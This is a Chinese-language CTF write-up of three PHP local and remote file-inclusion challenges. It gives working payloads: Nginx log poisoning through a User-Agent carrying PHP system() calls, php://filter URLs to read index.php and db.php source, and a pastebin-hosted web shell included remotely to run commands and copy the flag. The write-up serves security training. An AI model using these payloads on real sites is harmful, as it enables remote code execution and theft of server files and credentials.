## 题目 7：PHP LFI/RFI Code Executor（日志包含实战）
- **考点**：本地文件包含（LFI）、伪协议过滤绕过、Nginx 日志投毒（Log Poisoning）、RCE
- **环境**：Web 靶场在线环境、Burp Suite

## 解题步骤
1. **探测路径与过滤**：
   - 输入 `/var/log/nginx/access_log`，页面回显报错 `No such file or directory`，并泄露了网站绝对路径 `/var/www/html/`。
   - 输入 `php://filter` 等伪协议，页面提示 `Invalid input`，说明伪协议被 WAF 过滤。
2. **日志投毒（Log Poisoning）**：
   - 既然伪协议走不通，尝试包含 Nginx 的真实日志路径 `/var/log/nginx/access.log`。
   - 开启 Burp Suite 拦截，修改请求头中的 `User-Agent` 为：`<?= system('ls'); ?>`（绕过对 php 关键字的可能过滤）。
   - 放行请求，将恶意代码写入服务器日志。
3. **触发代码执行**：
   - 在网页输入框包含日志文件：`/var/log/nginx/access.log`。
   - 成功回显当前目录文件列表，发现 `flag.php`。
4. **读取 Flag**：
   - 再次通过 Burp 拦截，修改 `User-Agent` 为：`<?= system('cat flag.php'); ?>`（或绝对路径 `cat /flag.php`）。
   - 再次包含日志文件，成功获取 Flag。


## 复盘与总结
- **信息泄露的价值**：靶场报错暴露了服务器的绝对路径（`/var/www/html/`），这是后续盲猜和路径穿越的重要基石。
- **日志包含的本质**：只要 `include` 能够读取日志文件，而日志文件又记录了我们可控的输入（如 UA 头、URL 参数），即可实现代码执行。
- **WAF 绕过意识**：遇到 `php://` 被拦截时，不要死磕伪协议。转向读取系统本地文件（`/etc/passwd`、日志文件）往往能柳暗花明。

## 题目 8：PHP LFI/RFI Code Executor（源码审计与顺藤摸瓜）
- **考点**：PHP 文件包含（LFI）、`php://filter` 伪协议、Base64 源码审计
- **环境**：Web 靶场在线环境

## 源码审计（破局关键）
1. 尝试直接包含 `index.php` 无回显，使用 `php://filter` 伪协议读取其 Base64 源码并解码：
   `?file=php://filter/read=convert.base64-encode/resource=index.php`
2. 审计源码发现两个重点：
   - **正则拦截**：出题人写了 `preg_match('/log|nginx|access/', ...)` 拦截日志包含；并且对输出内容做了正则白名单限制 `/[^a-zA-Z0-9\/\+=]/`，企图封杀常规的一句话木马。
   - **隐藏文件**：源码第 67 行左右存在 `include "db.php";`，这是一个极其关键的提示。

## 解题步骤
1. **伪协议读源码**：利用 `php://filter` 绕过直接执行的限制，成功读取并解码了 `index.php` 源码，发现了 `db.php` 的存在。
2. **读取隐藏文件**：如法炮制，构造 Payload 读取 `db.php`：
   `?file=php://filter/read=convert.base64-encode/resource=db.php`
3. **获取 Flag**：将 `db.php` 解码后，发现 Flag 直接明文硬编码（或藏在注释/变量）在其中，成功通关。

## 复盘与总结
- **源码泄露是第一生产力**：在 CTF 和真实渗透中，拿到源码就等于拿到了一半的分数。`php://filter` 是 LFI 题目里神挡杀神、佛挡杀佛的利器。
- **开发者思维**：出题人可能把 flag 藏在了数据库连接配置文件（`db.php`）里，这是模拟真实开发中密码硬编码的漏洞。
- **绕过思路的优化**：虽然这题可以通过日志投毒（修改 UA + 包含日志）强行 RCE，但直接读取配置文件（`db.php`）不仅速度更快，而且完美避开了正则和关键字过滤的坑。

## RFI is fun
**考点**：远程文件控制

**steps**:
- 尝试`php data `为协议失败
- 推测`flag.*`读取为空白-> `include`
- 在`pastebin`上创建名为shell.txt文件，写入`<?= system($_GET['cmd']); ?>`得到其网址（我忘了hhh）
- 尝试`/?path=url....../raw/....&cmd=ls`得到`flag.php index.php`
- `&cmd=cat%20flag.php` 被禁 使用 flag.* 读取空白
- 决定使用复制->在pastebin上类似地`shell.txt`,写入`<?= copy('flag.php', '1.txt'); ?>`
- `/?path=....`后不报错
- 直接删去path加上`/1.txt`得到flag

**总结**：
- 这次是真的有趣，flag需要复制